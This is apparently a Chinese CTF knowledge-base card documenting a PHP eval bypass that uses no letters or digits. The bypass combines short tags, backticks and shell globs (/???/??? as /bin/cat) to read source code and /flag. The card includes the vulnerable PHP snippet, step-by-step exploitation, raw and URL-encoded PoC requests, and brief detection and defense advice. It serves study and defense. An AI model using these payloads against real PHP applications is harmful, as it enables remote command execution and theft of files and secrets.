---
id: web-php-rce-eval-no-alnum-shorttag-backtick-glob-cat-read-file
title: eval 无字母数字极限绕过（无需上传）：短标签 <?= 配反引号与 shell glob，???/??? 展开为 /bin/cat、%20 代空格、/???/???/????/* 通配目录读源码/flag（≤35 字符）
type: scenario
domain: web
path: web/php/rce
technique: eval-no-alnum-shorttag-backtick-glob-cat-read-file
tags:
- web
- php
- eval
- rce
- no-alnum
- short-tag
- backtick
- glob
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1405
  verified_at: '2026-12-20T05:13:02+08:00'
  notes: 已对照原文与图 02（源码截图：strlen>35、preg_match /[A-Za-z0-9_$]+/、getFlag 读 /flag）核对：???/???=>/bin/cat、%20 代空格、<?= 短标签+反引号+glob 的演化与读 flag payload 均与原文一致；卡内已指出原文直接读 flag 一行写作单引号属笔误、应为反引号；带分号版本解码后 34 字符仍 ≤35。dedup 仅命中自身，与需上传临时文件的短标签 glob 卡（web-php-rce-eval-no-alnum-shorttag-backtick-glob-tmp-upload）触发条件不同（无需上传点），保留。
url: /docs/web/php/rce/web-php-rce-eval-no-alnum-shorttag-backtick-glob-cat-read-file/
draft: false
kb_aliases:
- 无字母数字 eval glob /bin/cat
- ???/??? 等于 /bin/cat
- 反引号 glob 读 flag
- 短标签 反引号 无字母
- eval 长度 35 绕过
- PHP 无字母 读文件
---

## 一句话结论

`eval($code)` 前限制了长度（≤35）并用正则封杀字母数字等（`preg_match("/[A-Za-z0-9_$]+/",$code)`）时，可完全不用上传文件：用 `?>` 闭合原 PHP、`<?=` 短标签 echo、反引号执行 shell，并用 shell glob 的 `?` 通配代替字母——`/???/???` 展开为 `/bin/cat`、`%20`（URL 解码为空格）分隔参数、`/???/???/????/*` 展开为 `/bin/cat /var/www/html/*` 读源码；看到 `getFlag()` 读 `/flag` 后，`?><?=`/???/???%20/????`;?>` 直接读出 flag。

## 原理

- 过滤形态（原文第一题）：
  ```php
  $code = $_GET['code'];
  if(strlen($code)>35){ die("Long."); }
  if(preg_match("/[A-Za-z0-9_$]+/",$code)){ die("NO."); }
  @eval($code);
  ```
  即长度 ≤35，且不能出现大小写字母、数字、下划线、`$`。
- `?>` 结束 PHP 模式；`<?=` 是 echo 短标签（原文环境 `short_open_tag=on`；PHP 5.4+ 起 `<?=` 恒可用不受该开关影响）；反引号是 shell 执行运算符（等价 `shell_exec`，输出直接回显）。
- glob 拼词：shell 在执行命令前做路径名展开，`?` 匹配任意单字符。原文实测 `???/???` → `/bin/cat`；用绝对路径写 `/???/???` 即 `/bin/cat`。`%20` 会被 PHP URL 解码成空格（占 1 字符），`/???/???/????/*` → `/bin/cat /var/www/html/*`，用 `*` 通配掉目录下文件名/扩展名，省字符也省长度。
- 原文演化过程：先写 `$_=`/???/???%20/???/???/????/*`;?><?=$_?>`（41 字符左右，超长且踩 `$`、`_` 黑名单），再改成 `?><?=`/???/???%20/???/???/????/*`?>`——去掉变量赋值、直接 `<?=` echo 反引号输出（解码后 33 字符 ≤35）。读出源码 `function getFlag(){ $flag = file_get_contents('/flag'); echo $flag; }` 后，直接 `?><?=`/???/???%20/????`;?>` 即 `/bin/cat /flag`。
- 长度核算：`?><?=`/???/???%20/???/???/????/*`?>` 原文 35 字符（`%20` 解码成空格后 33）；`?><?=`/???/???%20/????`;?>` 24 字符。
- 说明：原文“直接读 flag 文件”那行写作 `<?='...';?>`，应为反引号 `<?=`/???/???%20/????`;?>`；单引号形式只会 echo 字面字符串、不会执行。

## 触发条件

- 存在 `eval($code)`，过滤为「长度上限 + 字母数字（含 `$`、`_`）黑名单」，但放行 `? > < = ; / . * %` 与反引号。
- 短标签可用（`short_open_tag=On`，原文环境；或 PHP ≥5.4 的 `<?=`）。
- 反引号/`shell_exec` 未被 `disable_functions` 禁用；系统存在可被 glob 展开的二进制路径（如 `/bin/cat`）。
- 目标文件路径、目录可用 `?`/`*` 通配表达（如 `/flag`、`/var/www/html/*`）。

## 利用步骤

1. 读源码确认长度上限、黑名单字符集与短标签可用。
2. 提交 `?><?=`/???/???%20/???/???/????/*`;?>`：关标签 → 短标签 echo → 反引号 → glob 版本 `/bin/cat /var/www/html/*` 列读源码。
3. 从源码得到 flag 位置（如 `file_get_contents('/flag')`），提交 `?><?=`/???/???%20/????`;?>` 读取。
4. 若超长：删掉 `$_=` 赋值改用 `<?=` 直出，或用 `*` 通配缩短路径；若 `/bin/cat` 不在 glob 命中，可换 `/???/???/?????` 等路径试探。
5. 看回显取 flag。

## PoC

```
GET /?code=?><?=`/???/???%20/???/???/????/*`;?> HTTP/1.1

GET /?code=?><?=`/???/???%20/????`;?> HTTP/1.1
```

URL 编码形态（`%20` 解码为空格；反引号等符号需编码）：

```
GET /?code=%3F%3E%3C%3F%3D%60%2F%3F%3F%3F%2F%3F%3F%3F%20%2F%3F%3F%3F%2F%3F%3F%3F%2F%3F%3F%3F%3F%2F%2A%60%3F%3E HTTP/1.1
GET /?code=%3F%3E%3C%3F%3D%60%2F%3F%3F%3F%2F%3F%3F%3F%20%2F%3F%3F%3F%3F%60%3B%3F%3E HTTP/1.1
```

## 变体与关联

- 关联 web-php-rce-eval-no-alnum-shorttag-backtick-glob-tmp-upload（同为 `?><?=` + 反引号 + glob 的 eval 无字母数字绕过，但需同一请求上传临时文件并用 `.` source 执行；本卡**不需要上传**，靠 glob 直接展开已有路径 `/bin/cat` 与目标文件）。
- 关联 web-php-rce-command-glob-tmp-upload-charclass-source、web-php-rce-regex-whitelist-glob-tmp-upload-exec（system 入参的临时文件 glob 原语）。
- 关联 web-php-rce-eval-whitelist-length-base-convert-hex2bin-get-bridge（标识符白名单 + 80 字符限制）、web-php-rce-eval-length-limit-superglobal-trampoline（17 字符超短 trampoline）。
- 变体：`%20` 换 `%09` 等空白；`$`/`_` 未被禁时还能用变量与 `${}`（原文另一题用 XOR 造 `_GET` 变量函数，见 web-php-rce-dedecms-stringmix-xor-get-variable-function-bypass、web-php-rce-no-alnum-variable-variable-xor-short-webshell）。
- 边界：`short_open_tag=Off` 且 PHP <5.4 时 `<?=` 不可用；`disable_functions` 禁反引号/shell_exec 则失效；`open_basedir` 限制读路径。

## 检测与防御

- 检测：code 参数含 `<?=`、反引号、`???/` glob、`%20`；eval 参数全是符号且很短。
- 防御：禁用 eval 用户输入；关闭短标签；用严格白名单（枚举），不要只做“禁止字母数字”黑名单；`disable_functions` 覆盖 shell_exec/反引号；`open_basedir` 限制文件读取。
